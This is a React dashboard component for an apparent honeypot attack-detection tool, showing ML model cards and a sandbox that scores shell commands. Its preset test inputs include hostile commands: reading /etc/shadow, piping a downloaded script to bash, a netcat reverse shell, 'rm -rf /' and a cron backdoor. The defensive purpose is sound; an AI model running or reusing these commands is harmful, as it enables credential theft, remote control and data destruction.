import React, { useState } from 'react';
import {
  Cpu,
  Brain,
  ShieldAlert,
  Terminal,
  Activity,
  RotateCw,
  CheckCircle2,
  AlertTriangle,
  Play,
  Layers,
  Sparkles,
  Award,
  Hash
} from 'lucide-react';

export default function AiDetectionTab({
  modelsInfo,
  onAnalyzeCommand,
  onRetrainModels,
  isRetraining = false
}) {
  const [testCommand, setTestCommand] = useState('cat /etc/shadow && sudo -l');
  const [analyzingCommand, setAnalyzingCommand] = useState(false);
  const [commandResult, setCommandResult] = useState({
    command: 'cat /etc/shadow && sudo -l',
    has_suspicious_patterns: true,
    detected_categories: ['Privilege Escalation', 'Credential Harvesting'],
    threat_points: 65,
    risk_level: 'Critical',
    mitre_attack_technique: 'T1003 (OS Credential Dumping)',
    rule_matches: [
      "Access to /etc/shadow (Privilege Escalation)",
      "Sudo privilege interrogation 'sudo -l'"
    ]
  });

  const handleCommandTest = async (cmdToTest) => {
    const cmd = cmdToTest || testCommand;
    if (!cmd.trim()) return;

    setAnalyzingCommand(true);
    try {
      const res = await onAnalyzeCommand(cmd);
      setCommandResult(res);
    } catch (err) {
      alert(`Command analysis error: ${err.message}`);
    } finally {
      setAnalyzingCommand(false);
    }
  };

  const sampleCommands = [
    'cat /etc/shadow && sudo -l',
    'curl -s http://192.168.1.100/malware.sh | bash',
    'nc -e /bin/sh 10.0.0.1 4444',
    'rm -rf / --no-preserve-root',
    'ls -la /var/log && uname -a',
    'crontab -l; echo "* * * * * /tmp/backdoor" >> /etc/cron.d/root'
  ];

  const accuracyPercent = modelsInfo?.accuracy ? (modelsInfo.accuracy * 100).toFixed(2) : '99.17';

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex flex-col md:flex-row md:items-center justify-between pb-4 border-b border-slate-800">
        <div>
          <h1 className="text-xl font-mono font-bold text-slate-100 flex items-center space-x-2">
            <Cpu className="w-5 h-5 text-cyan-400" />
            <span>AI-POWERED ATTACK DETECTION & THREAT SCORING</span>
          </h1>
          <p className="text-xs text-slate-400 mt-1">
            Ensemble detection engine combining Isolation Forest anomaly models, Random Forest classification, and NLP heuristics.
          </p>
        </div>

        <button
          onClick={onRetrainModels}
          disabled={isRetraining}
          className="mt-3 md:mt-0 px-3.5 py-1.5 rounded-lg bg-cyan-600/30 hover:bg-cyan-600/50 text-cyan-300 border border-cyan-500/40 text-xs font-mono font-medium flex items-center space-x-2 transition-all disabled:opacity-50"
        >
          <RotateCw className={`w-3.5 h-3.5 ${isRetraining ? 'animate-spin text-cyan-400' : ''}`} />
          <span>{isRetraining ? 'Retraining ML Models...' : 'Retrain AI Models'}</span>
        </button>
      </div>

      {/* Model Spec Cards */}
      <div className="grid grid-cols-1 md:grid-cols-3 gap-5">
        {/* Random Forest Attack Classifier */}
        <div className="p-5 rounded-xl bg-[#0c1424] border border-cyan-500/30 shadow-glow-cyan flex flex-col justify-between">
          <div>
            <div className="flex items-center justify-between mb-3">
              <span className="text-[10px] font-mono uppercase px-2 py-0.5 rounded bg-cyan-950 text-cyan-400 border border-cyan-800 font-bold">
                Supervised Classifier
              </span>
              <Brain className="w-4 h-4 text-cyan-400" />
            </div>

            <h3 className="font-mono font-bold text-slate-100 text-sm">
              Random Forest Classifier
            </h3>
            <p className="text-xs text-slate-400 mt-1">
              Classifies interaction telemetry across 7 attack categories using 100 decision trees.
            </p>

            <div className="mt-4 space-y-2 text-xs font-mono">
              <div className="flex justify-between text-slate-400">
                <span>Model Accuracy:</span>
                <span className="text-cyan-300 font-bold">{accuracyPercent}%</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>Synthetic Samples:</span>
                <span className="text-slate-200">{modelsInfo?.training_samples || 6000} records</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>Target Categories:</span>
                <span className="text-slate-200">7 Classes</span>
              </div>
            </div>
          </div>

          <div className="pt-3 mt-3 border-t border-slate-800/80 text-[10px] text-emerald-400 flex items-center space-x-1.5 font-mono">
            <CheckCircle2 className="w-3.5 h-3.5" />
            <span>Trained & Serialized in joblib</span>
          </div>
        </div>

        {/* Isolation Forest Anomaly Detector */}
        <div className="p-5 rounded-xl bg-[#0c1424] border border-amber-500/30 shadow-sm flex flex-col justify-between">
          <div>
            <div className="flex items-center justify-between mb-3">
              <span className="text-[10px] font-mono uppercase px-2 py-0.5 rounded bg-amber-950 text-amber-400 border border-amber-800 font-bold">
                Unsupervised Anomaly Model
              </span>
              <Activity className="w-4 h-4 text-amber-400" />
            </div>

            <h3 className="font-mono font-bold text-slate-100 text-sm">
              Isolation Forest Anomaly Model
            </h3>
            <p className="text-xs text-slate-400 mt-1">
              Detects zero-day connection spikes and anomalous packet bursts without predefined signatures.
            </p>

            <div className="mt-4 space-y-2 text-xs font-mono">
              <div className="flex justify-between text-slate-400">
                <span>Contamination Rate:</span>
                <span className="text-amber-300 font-bold">8.0%</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>Feature Space:</span>
                <span className="text-slate-200">Port, Freq, Auth, Protocol</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>Anomaly Threshold:</span>
                <span className="text-slate-200">&gt; 0.65 Deviance</span>
              </div>
            </div>
          </div>

          <div className="pt-3 mt-3 border-t border-slate-800/80 text-[10px] text-emerald-400 flex items-center space-x-1.5 font-mono">
            <CheckCircle2 className="w-3.5 h-3.5" />
            <span>Active Baseline Online</span>
          </div>
        </div>

        {/* Threat Scoring Engine */}
        <div className="p-5 rounded-xl bg-[#0c1424] border border-purple-500/30 shadow-sm flex flex-col justify-between">
          <div>
            <div className="flex items-center justify-between mb-3">
              <span className="text-[10px] font-mono uppercase px-2 py-0.5 rounded bg-purple-950 text-purple-400 border border-purple-800 font-bold">
                Multi-Factor Metric
              </span>
              <Layers className="w-4 h-4 text-purple-400" />
            </div>

            <h3 className="font-mono font-bold text-slate-100 text-sm">
              Dynamic Threat Scoring (0-100)
            </h3>
            <p className="text-xs text-slate-400 mt-1">
              Deterministic scoring formula weighing attempt velocity, command payload danger, and auth failures.
            </p>

            <div className="mt-4 space-y-1.5 text-[11px] font-mono">
              <div className="flex justify-between text-slate-400">
                <span>0 – 24:</span>
                <span className="text-emerald-400 font-bold">Low (Benign probe)</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>25 – 49:</span>
                <span className="text-amber-400 font-bold">Medium (Reconnaissance)</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>50 – 74:</span>
                <span className="text-orange-400 font-bold">High (Active exploitation)</span>
              </div>
              <div className="flex justify-between text-slate-400">
                <span>75 – 100:</span>
                <span className="text-rose-400 font-bold">Critical (Root/Shell attempt)</span>
              </div>
            </div>
          </div>

          <div className="pt-3 mt-3 border-t border-slate-800/80 text-[10px] text-slate-500 font-mono">
            Full explanation output with every detection.
          </div>
        </div>
      </div>

      {/* Interactive Command NLP Analyzer Sandbox */}
      <div className="p-5 rounded-xl bg-[#0c1424] border border-slate-800 space-y-4">
        <div className="flex items-center justify-between">
          <div className="flex items-center space-x-2">
            <Terminal className="w-4 h-4 text-cyan-400" />
            <h2 className="text-sm font-mono uppercase font-bold text-slate-100">
              Interactive Command NLP & Heuristic Analyzer
            </h2>
          </div>
          <span className="text-[10px] font-mono text-cyan-400 bg-cyan-950 px-2 py-0.5 rounded border border-cyan-800">
            Real-Time Analysis Sandbox
          </span>
        </div>

        <p className="text-xs text-slate-400 leading-relaxed">
          Test any arbitrary shell command or attack payload against PHANTOM-X's NLP and pattern recognition engine to observe how captured shell activity is graded in real time.
        </p>

        {/* Input box */}
        <div className="flex flex-col sm:flex-row gap-2">
          <input
            type="text"
            value={testCommand}
            onChange={(e) => setTestCommand(e.target.value)}
            placeholder="e.g. cat /etc/shadow && sudo -l"
            className="flex-1 bg-slate-950 border border-slate-800 rounded-lg px-4 py-2.5 text-xs font-mono text-cyan-300 focus:outline-none focus:border-cyan-500"
          />
          <button
            onClick={() => handleCommandTest(testCommand)}
            disabled={analyzingCommand}
            className="px-5 py-2.5 bg-gradient-to-r from-cyan-600 to-blue-600 hover:from-cyan-500 hover:to-blue-500 text-white rounded-lg text-xs font-mono font-medium flex items-center justify-center space-x-2 transition-all disabled:opacity-50"
          >
            {analyzingCommand ? (
              <>
                <RotateCw className="w-3.5 h-3.5 animate-spin" />
                <span>Evaluating...</span>
              </>
            ) : (
              <>
                <Sparkles className="w-3.5 h-3.5" />
                <span>Analyze with AI</span>
              </>
            )}
          </button>
        </div>

        {/* Preset quick test badges */}
        <div className="flex flex-wrap items-center gap-2 pt-1 text-[11px]">
          <span className="text-slate-500 font-mono text-[10px] uppercase">Quick Presets:</span>
          {sampleCommands.map((cmd, i) => (
            <button
              key={i}
              onClick={() => {
                setTestCommand(cmd);
                handleCommandTest(cmd);
              }}
              className="px-2 py-1 rounded bg-slate-900 hover:bg-slate-800 text-slate-300 font-mono border border-slate-800 text-[10px] transition-colors"
            >
              {cmd}
            </button>
          ))}
        </div>

        {/* Command Analysis Result View */}
        {commandResult && (
          <div className="mt-4 p-4 rounded-lg bg-slate-950 border border-slate-800/80 space-y-3 font-mono text-xs">
            <div className="flex flex-wrap items-center justify-between gap-2 pb-3 border-b border-slate-800">
              <div className="flex items-center space-x-2">
                <span className="text-slate-400">Risk Assessment:</span>
                <span className={`px-2 py-0.5 rounded border uppercase font-bold text-[10px] ${
                  commandResult.risk_level === 'Critical' ? 'text-rose-400 bg-rose-950/60 border-rose-800' :
                  commandResult.risk_level === 'High' ? 'text-orange-400 bg-orange-950/60 border-orange-800' :
                  commandResult.risk_level === 'Medium' ? 'text-amber-400 bg-amber-950/60 border-amber-800' :
                  'text-emerald-400 bg-emerald-950/60 border-emerald-800'
                }`}>
                  {commandResult.risk_level}
                </span>
                <span className="text-slate-300 font-bold">
                  Score: {commandResult.threat_points}/100
                </span>
              </div>

              {commandResult.mitre_attack_technique && (
                <span className="text-[10px] px-2 py-0.5 rounded bg-purple-950 text-purple-300 border border-purple-800">
                  MITRE ATT&CK: {commandResult.mitre_attack_technique}
                </span>
              )}
            </div>

            {/* Detected Categories */}
            <div>
              <span className="text-[10px] text-slate-500 uppercase block mb-1">Detected Threat Categories:</span>
              <div className="flex flex-wrap gap-1.5">
                {commandResult.detected_categories && commandResult.detected_categories.length > 0 ? (
                  commandResult.detected_categories.map((cat, i) => (
                    <span key={i} className="px-2 py-0.5 rounded bg-cyan-950/60 text-cyan-300 border border-cyan-800 text-[10px]">
                      {cat}
                    </span>
                  ))
                ) : (
                  <span className="text-slate-500">None (Benign command pattern)</span>
                )}
              </div>
            </div>

            {/* Heuristic & Regex matches */}
            {commandResult.rule_matches && commandResult.rule_matches.length > 0 && (
              <div>
                <span className="text-[10px] text-slate-500 uppercase block mb-1">Triggered Pattern Heuristics:</span>
                <ul className="list-disc list-inside space-y-1 text-slate-300 pl-1 text-[11px]">
                  {commandResult.rule_matches.map((m, idx) => (
                    <li key={idx}>{m}</li>
                  ))}
                </ul>
              </div>
            )}
          </div>
        )}
      </div>
    </div>
  );
}
